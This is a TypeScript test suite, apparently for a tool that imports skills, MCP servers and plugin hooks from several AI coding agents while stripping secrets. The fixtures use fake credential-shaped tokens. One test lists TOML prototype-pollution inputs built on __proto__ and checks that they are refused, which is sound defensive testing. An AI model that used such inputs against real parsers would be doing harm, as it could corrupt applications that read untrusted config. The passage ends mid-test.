import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { parseToml } from '../src/skills/toml.js';
import { cleanServer } from '../src/skills/mcp.js';
import { scanAgents } from '../src/skills/scan.js';
import { importItems, loadAllMcp, loadMcp, planImport } from '../src/skills/import.js';
import { disableHook, enableHook, loadPluginRecord } from '../src/skills/plugins.js';
import { runImportCommand } from '../src/skills/cli.js';
import { slashEntries } from '../src/skills/menu.js';
import { loadProjectSkills } from '../src/design/skills.js';
import { resolveCommand } from '../src/cli/command.js';

// Fixture folders laid out the way each agent keeps them (see
// docs/guides/import.md for where each path comes from). Secret values are
// made up but shaped like real ones, so the secret checks see them.
const FAKE_KEY = 'sk-' + 'a'.repeat(40);
const FAKE_BEARER = 'Bearer ' + 'b'.repeat(40);

function write(file: string, text: string) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, text);
}

function fixture() {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'acp-import-home-'));
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'acp-import-project-'));
  execFileSync('git', ['init', '-q'], { cwd: root });

  // Claude Code
  write(path.join(home, '.claude/skills/review-helper/SKILL.md'), '---\nname: review-helper\ndescription: Reviews a diff for missed tests.\n---\nRead the diff.\n');
  write(path.join(home, '.claude/skills/review-helper/LICENSE'), 'MIT License\n');
  write(path.join(home, '.claude/skills/review-helper/notes/extra.md'), 'More notes.\n');
  write(path.join(home, '.claude/skills/leaky/SKILL.md'), `---\ndescription: Has a key in it.\n---\nUse api_key = ${FAKE_KEY}\n`);
  write(path.join(home, '.claude/commands/standup.md'), '---\ndescription: Write my standup.\n---\nSummarise yesterday for $ARGUMENTS.\n');
  write(path.join(home, '.claude.json'), JSON.stringify({
    numStartups: 3,
    mcpServers: { github: { type: 'stdio', command: 'npx', args: ['-y', 'gh-mcp', '--token', 'ghp_' + 'c'.repeat(36)], env: { GITHUB_TOKEN: 'ghp_' + 'd'.repeat(36), LOG_LEVEL: 'info' } } },
    projects: { [root]: { mcpServers: { local: { command: 'node', args: ['server.js'] } } } },
  }));
  write(path.join(root, '.mcp.json'), JSON.stringify({ mcpServers: { docs: { type: 'http', url: 'https://user:pw@docs.example.com/mcp?key=abc123', headers: { Authorization: FAKE_BEARER } } } }));
  write(path.join(root, '.claude/skills/project-only/SKILL.md'), '---\ndescription: A project skill.\n---\nBody.\n');
  // A plugin: its skill can move, its hooks cannot.
  const pluginDir = path.join(home, '.claude/plugins/cache/market/helper/1.0.0');
  write(path.join(pluginDir, '.claude-plugin/plugin.json'), JSON.stringify({ name: 'helper', description: 'A helper plugin' }));
  write(path.join(pluginDir, 'skills/plan-it/SKILL.md'), '---\ndescription: Plans a change.\n---\nPlan.\n');
  write(path.join(pluginDir, 'LICENSE'), 'Apache-2.0\n');
  // Its MCP servers, a subagent and hooks can be imported; language servers cannot.
  write(path.join(pluginDir, '.mcp.json'), JSON.stringify({ mcpServers: {
    notes: { command: 'node', args: ['${CLAUDE_PLUGIN_ROOT}/server.js', '--key', FAKE_KEY], env: { NOTES_TOKEN: FAKE_KEY } },
    'helper-web': { type: 'http', url: 'https://helper.example.com/mcp' },
  } }));
  write(path.join(pluginDir, 'agents/reviewer.md'), '---\nname: reviewer\ndescription: Reviews a change before merge.\ntools: Read, Grep\nmodel: sonnet\ncolor: blue\n---\nYou review changes.\n');
  write(path.join(pluginDir, 'scripts/check.sh'), '#!/bin/sh\necho checked\n');
  write(path.join(pluginDir, 'hooks/hooks.json'), JSON.stringify({ hooks: {
    PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'sh "${CLAUDE_PLUGIN_ROOT}/scripts/check.sh" pre', timeout: 10 }] }],
    Stop: [{ hooks: [{ type: 'command', command: 'echo done' }, { type: 'prompt', prompt: 'Is the task finished?' }] }],
  } }));
  write(path.join(pluginDir, '.lsp.json'), '{}');
  write(path.join(home, '.claude/plugins/installed_plugins.json'), JSON.stringify({ version: 2, plugins: { 'helper@market': [{ scope: 'user', installPath: pluginDir, version: '1.0.0' }] } }));

  // Codex
  write(path.join(home, '.agents/skills/tidy/SKILL.md'), '---\nname: tidy\ndescription: Tidies imports.\nlicense: MIT\n---\nTidy.\n');
  write(path.join(home, '.agents/skills/tidy/scripts/run.sh'), 'echo hi\n');
  write(path.join(home, '.agents/skills/tidy/.env'), `KEY=${FAKE_KEY}\n`);
  write(path.join(home, '.codex/skills/legacy-skill/SKILL.md'), '---\ndescription: Old place.\n---\nOld.\n');
  write(path.join(home, '.codex/prompts/fixup.md'), '---\ndescription: Fix the last commit.\n---\nFix $1.\n');
  write(path.join(home, '.codex/config.toml'), [
    'model = "gpt-5"',
    '',
    '[plugins."figma@openai-curated"]',
    'enabled = true',
    '',
    '[mcp_servers.search]',
    'url = "https://search.example.com/mcp"',
    'bearer_token_env_var = "SEARCH_TOKEN"',
    '',
    '[mcp_servers.search.http_headers]',
    `Authorization = "${FAKE_BEARER}"`,
    '',
    '[mcp_servers.zai]',
    'command = "npx"',
    'args = ["-y", "@z/mcp-server"] # trailing comment',
    'startup_timeout_sec = 20',
    '',
    '[mcp_servers.zai.env]',
    `Z_AI_API_KEY = "${FAKE_KEY}"`,
    'Z_AI_MODE = "ZHIPU"',
    '',
  ].join('\n'));

  // OpenCode
  write(path.join(home, '.config/opencode/opencode.jsonc'), `{
  // comments are allowed here
  "$schema": "https://opencode.ai/config.json",
  "plugin": ["opencode-wakatime"],
  "mcp": {
    "ruflo": { "type": "local", "command": ["npx", "ruflo", "mcp"], "environment": { "TRANSPORT": "stdio" }, "enabled": true },
    "remote-one": { "type": "remote", "url": "https://r.example.com/mcp", "headers": { "X-Api-Key": "{env:R_KEY}" } },
  },
}`);
  write(path.join(home, '.config/opencode/commands/ship.md'), '---\ndescription: Ship it.\n---\nShip.\n');
  write(path.join(root, '.opencode/plugins/notify.js'), 'export default async () => ({})\n');
  write(path.join(root, '.opencode/skills/os-skill/SKILL.md'), '---\ndescription: OpenCode project skill.\n---\nBody.\n');
  return { home, root };
}

// ---- Reading the agents' files ----

test('the TOML reader handles the parts Codex config uses', () => {
  const data = parseToml([
    'a = "x" # comment',
    "b = 'lit'",
    'n = 3',
    't = true',
    'arr = ["one", "two",',
    '  "three"]',
    'inline = { k = "v", n = 1 }',
    '[x."quoted.key"]',
    'y = "z"',
    '[x."quoted.key".sub]',
    'q = "has # hash"',
  ].join('\n'));
  assert.deepEqual(data, { a: 'x', b: 'lit', n: 3, t: true, arr: ['one', 'two', 'three'], inline: { k: 'v', n: 1 }, x: { 'quoted.key': { y: 'z', sub: { q: 'has # hash' } } } });
});

test('a TOML key named __proto__ is refused and cannot change every object', () => {
  // A cloned repository's .codex/config.toml is read by acp import without asking.
  const inputs = [
    '[__proto__]\npolluted = "x"',
    '__proto__.polluted = "x"',
    '["__proto__"]\npolluted = "x"',
    'a = { __proto__ = { polluted = "x" } }',
    '[a]\n__proto__ = { polluted = "x" }',
  ];
  try {
    for (const input of inputs) {
      assert.throws(() => parseToml(input), /__proto__/, input);
      assert.equal(({} as Record<string, unknown>).polluted, undefined, input);
    }
  } finally { delete (Object.prototype as Record<string, unknown>).polluted; }
});

test('TOML names that objects inherit are read as ordinary tables', () => {
  assert.deepEqual(parseToml('[constructor]\na = 1\n[toString.x]\nb = 2'), { constructor: { a: 1 }, toString: { x: { b: 2 } } });
});

test('a scan finds skills, commands, MCP servers and plugins, grouped by agent', () => {
  const { home, root } = fixture();
  const found = scanAgents({ home, root });
  const ids = found.items.map(item => item.id).sort();
  for (const id of [
    'claude:skill:review-helper', 'claude:skill:leaky', 'claude:skill:project-only', 'claude:command:standup',
    'claude:mcp:github', 'claude:mcp:local', 'claude:mcp:docs', 'claude:skill:plan-it',
    'codex:skill:tidy', 'codex:skill:legacy-skill', 'codex:command:fixup', 'codex:mcp:search', 'codex:mcp:zai',
    'opencode:command:ship', 'opencode:mcp:ruflo', 'opencode:mcp:remote-one', 'opencode:skill:os-skill',
  ]) assert.ok(ids.includes(id), `missing ${id} in ${ids.join(', ')}`);
  // Where it came from is shown, so the person knows which copy they pick.
  const plugin = found.items.find(item => item.id === 'claude:skill:plan-it');
  assert.match(plugin!.from, /plugin helper/);
  assert.equal(found.items.find(item => item.id === 'claude:mcp:local')!.from, 'Claude Code, this project only (~/.claude.json)');
});

test('what cannot be moved is reported with the reason', () => {
  const { home, root } = fixture();
  const { cannotMove } = scanAgents({ home, root });
  const text = cannotMove.map(entry => `${entry.agent} ${entry.name}: ${entry.reason}`).join('\n');
  // Plugin MCP servers, subagents and command hooks are importable now; the rest stays.
  assert.match(text, /claude helper: .*language servers/i);
  assert.doesNotMatch(text, /sub-agents|start from the plugin folder|hooks run on/);
  assert.match(text, /claude helper: .*prompt hook/i);
  assert.match(text, /codex figma@openai-curated: .*Codex/);
  assert.match(text, /opencode opencode-wakatime: .*OpenCode/);
  assert.match(text, /opencode notify\.js: .*OpenCode/);
});

test('a scan of a computer with none of these agents finds nothing and does not fail', () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'acp-import-empty-'));
  const found = scanAgents({ home, root: home });
  assert.deepEqual(found.items, []);
});

test('a config file that is not valid is reported, not thrown', () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'acp-import-bad-'));
  write(path.join(home, '.codex/config.toml'), '[mcp_servers.x\ncommand = ');
  write(path.join(home, '.claude.json'), '{ not json');
  const found = scanAgents({ home, root: home });
  assert.equal(found.items.length, 0);
  assert.equal(found.problems.length, 2);
});

// ---- Secrets ----

test('an MCP server keeps its names and command, and loses every secret value', () => {
  const cleaned = cleanServer({
    command: 'npx', args: ['-y', 'gh-mcp', '--token', 'ghp_' + 'c'.repeat(36), `--api-key=${FAKE_KEY}`, 'API_KEY=abcdefgh12345678xyz'],
    env: { GITHUB_TOKEN: 'secret-value', LOG_LEVEL: 'info' },
    url: undefined, headers: {},
  });
  assert.equal(cleaned.server.command, 'npx');
  assert.deepEqual(cleaned.server.args, ['-y', 'gh-mcp', '--token', '<removed>', '--api-key=<removed>', 'API_KEY=<removed>']);
  assert.deepEqual(cleaned.server.env, ['GITHUB_TOKEN', 'LOG_LEVEL']);
  assert.ok(cleaned.removed.length >= 5);
  assert.doesNotMatch(JSON.stringify(cleaned.server), /ghp_|sk-|secret-value|abcdefgh/);
});

test('a remote server keeps the address but not the password, query or header values', () => {
  const cleaned = cleanServer({ url: 'https://user:pw@docs.example.com/mcp?key=abc123', headers: { Authorization: FAKE_BEARER } });
  assert.equal(cleaned.server.url, 'https://docs.example.com/mcp');
  assert.deepEqual(cleaned.server.headers, ['Authorization']);
  assert.doesNotMatch(JSON.stringify(cleaned.server), /pw@|abc123|Bearer/);
});

test('a header passed as an argument keeps its name and loses its value', () => {
  // mcp-remote and similar bridges take headers as arguments.
  const cleaned = cleanServer({
    command: 'npx',
    args: ['mcp-remote', 'https://mcp.example.com/sse', '--header', 'Authorization: Bearer short-token-1', '-H', 'X-Team: acme-7', 'Cookie:session=abc'],
  });
  assert.deepEqual(cleaned.server.args, ['mcp-remote', 'https://mcp.example.com/sse', '--header', 'Authorization: <removed>', '-H', 'X-Team: <removed>', 'Cookie: <removed>']);
  assert.doesNotMatch(JSON.stringify(cleaned.server), /short-token|acme-7|session=abc/);
});

test('a header name with any punctuation HTTP allows still loses its value', () => {
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', '--header', 'X.Api.Key: private-value-7', '-H', "X_Team~Id!: acme-8", '-H', 'no colon here-9'] });
  assert.deepEqual(cleaned.server.args, ['mcp-remote', '--header', 'X.Api.Key: <removed>', '-H', 'X_Team~Id!: <removed>', '-H', '<removed>']);
  assert.doesNotMatch(JSON.stringify(cleaned.server), /private-value|acme-8|colon here/);
});

test('a header whose name looks like a secret is removed whole, name included', () => {
  const name = `X.${'ghp_' + 'a'.repeat(36)}`;
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', '--header', `${name}: unused`, '-H', 'X-Team: acme-9'] });
  assert.deepEqual(cleaned.server.args, ['mcp-remote', '--header', '<removed>', '-H', 'X-Team: <removed>']);
  assert.doesNotMatch(JSON.stringify(cleaned), /ghp_a/);
});

test('a key in a path part split off by a backslash is removed', () => {
  // The parser reads \ as / and resolves "..", which would drop the key unseen.
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', 'https://x.test/Zk81q7RtZk81q7RtZk81q7Rt\\..\\mcp'] });
  assert.doesNotMatch(JSON.stringify(cleaned.server), /Zk81q7Rt/);
  assert.ok(cleaned.removed.length > 0);
});

test('path text before an @ is not mistaken for a user name when a backslash ends the host', () => {
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', 'https://x.test\\Zk81q7RtZk81q7RtZk81q7Rt\\..\\a@b'] });
  assert.doesNotMatch(JSON.stringify(cleaned.server), /Zk81q7Rt/);
});

test('an address passed as an argument is cleaned like the server address', () => {
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', 'https://user:pw@mcp.example.com/mcp?api_key=k1'] });
  assert.deepEqual(cleaned.server.args, ['mcp-remote', 'https://mcp.example.com/mcp']);
});

test('a key kept in the address path is removed', () => {
  // Some hosted servers put the key in the path, e.g. /mcp/<key>/sse.
  const key = 'Zk81' + 'q7Rt'.repeat(7);
  const cleaned = cleanServer({ url: `https://actions.example.com/mcp/${key}/sse` });
  assert.equal(cleaned.server.url, 'https://actions.example.com/mcp/%3Cremoved%3E/sse');
  assert.ok(cleaned.removed.some(item => /path/.test(item)));
  // Ordinary words and version numbers stay.
  assert.equal(cleanServer({ url: 'https://docs.example.com/v1/model-context-protocol/server' }).server.url, 'https://docs.example.com/v1/model-context-protocol/server');
});

test('a key in the fragment of an address argument is removed', () => {
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', 'https://mcp.example.com/sse#token=abc123'] });
  assert.deepEqual(cleaned.server.args, ['mcp-remote', 'https://mcp.example.com/sse']);
  assert.ok(cleaned.removed.some(item => /fragment/.test(item)));
  assert.equal(cleanServer({ url: 'https://docs.example.com/mcp#token=abc' }).server.url, 'https://docs.example.com/mcp');
});

test('a path part that cannot be decoded keeps the rest of the address', () => {
  // %E0%A4%A is accepted by the URL parser but is not valid percent-encoded UTF-8.
  const cleaned = cleanServer({ url: 'https://mcp.example.com/v1/%E0%A4%A/sse' });
  assert.equal(cleaned.server.url, 'https://mcp.example.com/v1/%E0%A4%A/sse');
});

test('a key-shaped path part with a broken escape is still removed', () => {
  const key = 'Zk81' + 'q7Rt'.repeat(7);
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', `https://mcp.example.com/mcp/${key}%E0%A4%A/sse`] });
  assert.doesNotMatch(JSON.stringify(cleaned.server), new RegExp(key));
});

test('a secret split across path parts is caught on the whole address', () => {
  const cleaned = cleanServer({ url: 'https://mcp.example.com/x/token=abcd/efghijklmnopqrstuv/sse' });
  assert.doesNotMatch(JSON.stringify(cleaned.server), /efghijklmnop/);
  const arg = cleanServer({ command: 'npx', args: ['mcp-remote', 'https://mcp.example.com/x/token=abcd/efghijklmnopqrstuv/sse'] });
  assert.doesNotMatch(JSON.stringify(arg.server), /efghijklmnop/);
});

test('a key in the host name of an address argument is removed', () => {
  const host = 'sk-' + 'a'.repeat(20);
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', `https://${host}.example/mcp`] });
  assert.doesNotMatch(JSON.stringify(cleaned.server), new RegExp(host));
  assert.doesNotMatch(JSON.stringify(cleanServer({ url: `https://${host}.example/mcp` }).server), new RegExp(host));
});

test('a secret is judged on the whole path before any part is removed', () => {
  const address = 'https://mcp.example.com/token=abcdefghijklmnop/qrstuvwxyzabcdefghijklmnopqrstuv';
  for (const server of [cleanServer({ url: address }).server, cleanServer({ command: 'npx', args: ['mcp-remote', address] }).server]) {
    assert.doesNotMatch(JSON.stringify(server), /qrstuvwxyz|abcdefghijklmnop/);
  }
  assert.equal(cleanServer({ url: 'https://docs.example.com/v1/model-context-protocol/server' }).server.url, 'https://docs.example.com/v1/model-context-protocol/server');
});

test('a valid escape inside a key does not shorten it past the check', () => {
  const cleaned = cleanServer({ url: 'https://host.example/Zk81q7RtZk81q7RtZk81q7R%74%E0%A4%A' });
  assert.doesNotMatch(JSON.stringify(cleaned.server), /Zk81q7Rt/);
});

test('a secret is checked in the address as written, before the parser changes it', () => {
  const key = 'ghp_' + 'a'.repeat(36);
  // The parser resolves ".." and drops the key-bearing part before any check.
  const dotted = cleanServer({ command: 'mcp-remote', args: [`https://x.test/${key}/../mcp`] });
  assert.doesNotMatch(JSON.stringify(dotted.server), /ghp_/);
  // The parser lower-cases the host, so an upper-case key no longer matches.
  const aws = 'AKIA' + 'B'.repeat(16);
  const host = cleanServer({ command: 'mcp-remote', args: [`https://${aws}.example/mcp`] });
  assert.doesNotMatch(JSON.stringify(host.server), new RegExp(aws, 'i'));
  assert.doesNotMatch(JSON.stringify(cleanServer({ url: `https://x.test/${key}/../mcp` }).server), /ghp_/);
  // Ordinary addresses are kept exactly as written.
  assert.deepEqual(cleanServer({ command: 'npx', args: ['mcp-remote', 'https://Mcp.Example.com/sse'] }).server.args, ['mcp-remote', 'https://Mcp.Example.com/sse']);
});

test('a key-shaped path part the parser would drop is still removed', () => {
  const cleaned = cleanServer({ command: 'npx', args: ['mcp-remote', 'https://x.test/Zk81q7RtZk81q7RtZk81q7Rt/../mcp'] });
  assert.doesNotMatch(JSON.stringify(cleaned.server), /Zk81q7Rt/);
  assert.ok(cleaned.removed.length > 0);
});

test('a secret only in the query loses the query, not the address', () => {
  const token = 'ghp_' + 'c'.repeat(36);
  assert.equal(cleanServer({ url: `https://mcp.example.com/mcp?api_key=${token}` }).server.url, 'https://mcp.example.com/mcp');
  assert.deepEqual(cleanServer({ command: 'npx', args: ['mcp-remote', `https://mcp.example.com/mcp#t=${token}`] }).server.args, ['mcp-remote', 'https://mcp.example.com/mcp']);
});

// ---- Importing ----

test('nothing is written until the person confirms', () => {
  const { home, root } = fixture();
  const before = fs.readdirSync(root).sort();
  const result = runImportCommand(['claude:skill:review-helper', 'codex:mcp:zai'], { home, root });
  assert.equal(result.exitCode, 0);
  assert.match(result.output, /--yes/);
  assert.match(result.output, /Z_AI_API_KEY/);
  assert.deepEqual(fs.readdirSync(root).sort(), before);
});

test('a skill is copied whole, with its licence, into .acp/skills/ and is then a project skill', () => {
  const { home, root } = fixture();
  const report = importItems(scanAgents({ home, root }), ['claude:skill:review-helper'], { root, mode: 'copy' });
  assert.deepEqual(report.imported, ['claude:skill:review-helper']);
  const dir = path.join(root, '.acp/skills/review-helper');
  assert.ok(fs.existsSync(path.join(dir, 'SKILL.md')));
  assert.ok(fs.existsSync(path.join(dir, 'LICENSE')));
  assert.ok(fs.existsSync(path.join(dir, 'notes/extra.md')));
  assert.ok(loadProjectSkills(root).some(skill => skill.name === 'review-helper'));
});

test('a skill that holds a secret is refused, and files that hold credentials are left behind', () => {
  const { home, root } = fixture();
  const report = importItems(scanAgents({ home, root }), ['claude:skill:leaky', 'codex:skill:tidy'], { root, mode: 'copy' });
  assert.ok(report.refused.some(line => /leaky/.test(line) && /secret/i.test(line)));
  assert.equal(fs.existsSync(path.join(root, '.acp/skills/leaky')), false);
  assert.ok(fs.existsSync(path.join(root, '.acp/skills/tidy/SKILL.md')));
  assert.equal(fs.existsSync(path.join(root, '.acp/skills/tidy/.env')), false);
  assert.ok(report.notes.some(line => /\.env/.test(line)));
  // Scripts are copied, and the person is told, because an agent will run them.
  assert.ok(report.notes.some(line => /tidy/.test(line) && /script/i.test(line)));
});

test("a plugin's skill takes the plugin's licence with it", () => {
  const { home, root } = fixture();
  importItems(scanAgents({ home, root }), ['claude:skill:plan-it'], { root, mode: 'copy' });
  assert.match(fs.readFileSync(path.join(root, '.acp/skills/plan-it/LICENSE'), 'utf8'), /Apache/);
});

test('a slash command becomes a skill every agent can read', () => {
  const { home, root } = fixture();
  importItems(scanAgents({ home, root }), ['claude:command:standup'], { root, mode: 'copy' });
  const text = fs.readFileSync(path.join(root, '.acp/skills/standup/SKILL.md'), 'utf8');
  assert.match(text, /^---\nname: standup\ndescription: Write my standup\.\n/);
  assert.match(text, /Summarise yesterday/);
});

test('a skill already in .acp/skills/ is not overwritten', () => {
  const { home, root } = fixture();
  write(path.join(root, '.acp/skills/tidy/SKILL.md'), '---\ndescription: Mine.\n---\nMine.\n');
  const report = importItems(scanAgents({ home, root }), ['codex:skill:tidy'], { root, mode: 'copy' });
  assert.deepEqual(report.imported, []);
  assert.match(report.refused.join('\n'), /tidy.*already/);
  assert.match(fs.readFileSync(path.join(root, '.acp/skills/tidy/SKILL.md'), 'utf8'), /Mine/);
});

test('importing the same skill again refreshes ACP\'s own copy', () => {
  const { home, root } = fixture();
  importItems(scanAgents({ home, root }), ['codex:skill:tidy'], { root, mode: 'copy' });
  fs.appendFileSync(path.join(home, '.agents/skills/tidy/SKILL.md'), 'New line.\n');
  const report = importItems(scanAgents({ home, root }), ['codex:skill:tidy'], { root, mode: 'copy' });
  assert.deepEqual(report.imported, ['codex:skill:tidy']);
  assert.match(fs.readFileSync(path.join(root, '.acp/skills/tidy/SKILL.md'), 'utf8'), /New line/);
});

test('a linked skill points at the original and is kept out of Git', () => {
  const { home, root } = fixture();
  importItems(scanAgents({ home, root }), ['claude:skill:review-helper'], { root, mode: 'link' });
  const dir = path.join(root, '.acp/skills/review-helper');
  assert.ok(fs.lstatSync(dir).isSymbolicLink());
  assert.ok(loadProjectSkills(root).some(skill => skill.name === 'review-helper'));
  const exclude = fs.readFileSync(path.join(root, '.git/info/exclude'), 'utf8');
  assert.match(exclude, /^\/\.acp\/skills\/review-helper\/?$/m);
});

test('MCP servers are written to .acp/mcp.json without any secret value', () => {
  const { home, root } = fixture();
  const report = importItems(scanAgents({ home, root }), ['claude:mcp:github', 'claude:mcp:docs', 'codex:mcp:search', 'codex:mcp:zai', 'opencode:mcp:ruflo'], { root, mode: 'copy' });
  assert.equal(report.imported.length, 5);
  const text = fs.readFileSync(path.join(root, '.acp/mcp.json'), 'utf8');
  assert.doesNotMatch(text, /sk-a|ghp_|Bearer b|abc123|pw@|ZHIPU/);
  const config = JSON.parse(text);
  assert.deepEqual(config.servers.zai, { from: 'Codex, all projects (~/.codex/config.toml)', transport: 'stdio', command: 'npx', args: ['-y', '@z/mcp-server'], env: ['Z_AI_API_KEY', 'Z_AI_MODE'] });
  assert.deepEqual(config.servers.search.headers, ['Authorization']);
  assert.equal(config.servers.search.tokenEnv, 'SEARCH_TOKEN');
  assert.deepEqual(config.servers.ruflo.command, 'npx');
  assert.deepEqual(config.servers.ruflo.args, ['ruflo', 'mcp']);
  // The person is told which values to fill in again.
  assert.ok(report.notes.some(line => /Z_AI_API_KEY/.test(line)));
});

test('knowledge.md records what was imported, inside its own block, and keeps the rest', () => {
  const { home, root } = fixture();
  write(path.join(root, '.acp/knowledge.md'), '# Project knowledge\n\nUse pnpm.\n');
  importItems(scanAgents({ home, root }), ['claude:skill:review-helper', 'codex:mcp:zai'], { root, mode: 'copy' });
  importItems(scanAgents({ home, root }), ['codex:skill:tidy'], { root, mode: 'copy' });
  const text = fs.readFileSync(path.join(root, '.acp/knowledge.md'), 'utf8');
  assert.match(text, /Use pnpm\./);
  assert.equal(text.match(/<!-- acp:imported -->/g)?.length, 1);
  assert.match(text, /review-helper.*Reviews a diff/);
  assert.match(text, /tidy/);
  assert.match(text, /zai.*Z_AI_API_KEY/);
});

test('picking by plain name works when only one agent has it, and asks when several do', () => {
  const { home, root } = fixture();
  write(path.join(home, '.config/opencode/skills/tidy/SKILL.md'), '---\ndescription: Another tidy.\n---\nx\n');
  const found = scanAgents({ home, root });
  assert.deepEqual(planImport(found, ['standup']).picked.map(item => item.id), ['claude:command:standup']);
  assert.match(planImport(found, ['tidy']).problems.join('\n'), /codex:skill:tidy.*opencode:skill:tidy|opencode:skill:tidy.*codex:skill:tidy/);
  assert.match(planImport(found, ['nope']).problems.join('\n'), /nope/);
});

// ---- The command ----

test('acp import is one word and lists what it found, grouped by agent and type', () => {
  assert.deepEqual(resolveCommand(['import']), { command: 'import:scan', args: [] });
  assert.deepEqual(resolveCommand(['import', 'tidy', '--yes']), { command: 'import:scan', args: ['tidy', '--yes'] });
  const { home, root } = fixture();
  const result = runImportCommand([], { home, root });
  assert.equal(result.exitCode, 0);
  const output = result.output;
  const claude = output.indexOf('Claude Code');
  const codex = output.indexOf('Codex');
  assert.ok(claude >= 0 && codex > claude);
  assert.match(output, /Skills/);
  assert.match(output, /MCP servers/);
  assert.match(output, /Cannot be moved/);
  assert.doesNotMatch(output, /sk-a|ghp_|Bearer b|abc123|pw@/);
});

test('acp import --yes imports, and a second plain run shows it as imported', () => {
  const { home, root } = fixture();
  const result = runImportCommand(['codex:skill:tidy', 'codex:mcp:zai', '--yes'], { home, root });
  assert.equal(result.exitCode, 0, result.output);
  assert.match(result.output, /Imported 2/);
  assert.match(runImportCommand([], { home, root }).output, /tidy.*imported/);
});

test('acp import with a name that is not found fails and writes nothing', () => {
  const { home, root } = fixture();
  const result = runImportCommand(['missing-thing', '--yes'], { home, root });
  assert.equal(result.exitCode, 1);
  assert.equal(fs.existsSync(path.join(root, '.acp/skills')), false);
});

// ---- The slash menu ----

test("the slash menu lists ACP's words, then the project's skills with where each came from", () => {
  const { home, root } = fixture();
  importItems(scanAgents({ home, root }), ['claude:skill:review-helper', 'claude:command:standup'], { root, mode: 'copy' });
  const entries = slashEntries(root);
  assert.ok(entries.some(entry => entry.label === '/memory' && entry.kind === 'command'));
  const skill = entries.find(entry => entry.label === '/review-helper');
  assert.ok(skill);
  assert.equal(skill!.kind, 'skill');
  assert.equal(skill!.about, 'Reviews a diff for missed tests.');
  assert.match(skill!.source ?? '', /Claude Code/);
  assert.ok(entries.some(entry => entry.label === '/standup'));
  // A skill can never hide one of ACP's own words.
  write(path.join(root, '.acp/skills/memory/SKILL.md'), '---\ndescription: Clash.\n---\nx\n');
  assert.equal(slashEntries(root).filter(entry => entry.label === '/memory').length, 1);
});

// ---- Plugin parts: MCP servers, subagents and hooks ----

const pluginDirOf = (home: string) => path.join(home, '.claude/plugins/cache/market/helper/1.0.0');
const ignoredByGit = (root: string, file: string) => {
  try { execFileSync('git', ['check-ignore', '-q', file], { cwd: root }); return true; } catch { return false; }
};

test("a scan lists a plugin's MCP servers, subagents and command hooks", () => {
  const { home, root } = fixture();
  const found = scanAgents({ home, root });
  const ids = found.items.map(item => item.id);
  for (const id of ['claude:mcp:notes', 'claude:mcp:helper-web', 'claude:agent:reviewer', 'claude:hook:helper-PreToolUse-1', 'claude:hook:helper-Stop-1']) assert.ok(ids.includes(id), `missing ${id} in ${ids.join(', ')}`);
  const hook = found.items.find(item => item.id === 'claude:hook:helper-PreToolUse-1')!;
  assert.match(hook.summary, /PreToolUse \(Bash\): sh "\$\{CLAUDE_PLUGIN_ROOT\}\/scripts\/check.sh" pre/);
  assert.equal(found.items.find(item => item.id === 'claude:agent:reviewer')!.summary, 'Reviews a change before merge.');
  // The list never shows a secret from the plugin's server either.
  assert.doesNotMatch(runImportCommand([], { home, root }).output, /sk-a/);
});

test('a plugin .mcp.json without the mcpServers wrapper is read too', () => {
  const { home, root } = fixture();
  write(path.join(pluginDirOf(home), '.mcp.json'), JSON.stringify({ flat: { command: 'uvx', args: ['flat-server'] } }));
  assert.ok(scanAgents({ home, root }).items.some(item => item.id === 'claude:mcp:flat'));
});

test("a plugin's MCP server stays on this computer, with the plugin folder filled in and no secret", () => {
  const { home, root } = fixture();
  const report = importItems(scanAgents({ home, root }), ['claude:mcp:notes'], { root, mode: 'copy' });
  assert.deepEqual(report.imported, ['claude:mcp:notes'], report.refused.join('\n'));
  // Not in the shared file that is committed to Git.
  assert.equal(loadMcp(root).notes, undefined);
  const text = fs.readFileSync(path.join(root, '.acp/local/plugins.json'), 'utf8');
  assert.doesNotMatch(text, /sk-a/);
  const server = loadPluginRecord(root).servers.notes;
  assert.equal(server.args![0], `${pluginDirOf(home)}/server.js`);
  assert.deepEqual(server.env, ['NOTES_TOKEN']);
  assert.match(server.local ?? '', /this computer only/);
  assert.ok(ignoredByGit(root, '.acp/local/plugins.json'));
  assert.ok(report.notes.some(line => /notes/.test(line) && /this computer only/.test(line)));
  // Every MCP server the project can use on this computer.
  assert.ok(loadAllMcp(root).notes);
});

test("a plugin server that needs another of the plugin's variables cannot be moved", () => {
  const { home, root } = fixture();
  write(path.join(pluginDirOf(home), '.mcp.json'), JSON.stringify({ mcpServers: { data: { command: 'node', args: ['${CLAUDE_PLUGIN_DATA}/db.js'] } } }));
  const found = scanAgents({ home, root });
  assert.equal(found.items.some(item => item.id === 'claude:mcp:data'), false);
  assert.match(found.cannotMove.map(entry => entry.reason).join('\n'), /CLAUDE_PLUGIN_DATA/);
});

test("a plugin's subagent is copied for Claude Code, kept out of Git, and listed as Claude Code only", () => {
  const { home, root } = fixture();
  const report = importItems(scanAgents({ home, root }), ['claude:agent:reviewer'], { root, mode: 'copy' });
  assert.deepEqual(report.imported, ['claude:agent:reviewer'], report.refused.join('\n'));
  const file = path.join(root, '.claude/agents/reviewer.md');
  assert.equal(fs.readFileSync(file, 'utf8'), fs.readFileSync(path.join(pluginDirOf(home), 'agents/reviewer.md'), 'utf8'));
  assert.ok(ignoredByGit(root, '.claude/agents/reviewer.md'));
  assert.ok(report.notes.some(line => /reviewer/.test(line) && /Claude Code only/.test(line)));
  assert.equal(loadPluginRecord(root).agents.reviewer.id, 'claude:agent:reviewer');
});

test('a subagent that holds a secret is refused, and one the project already has is left alone', () => {
  const { home, root } = fixture();
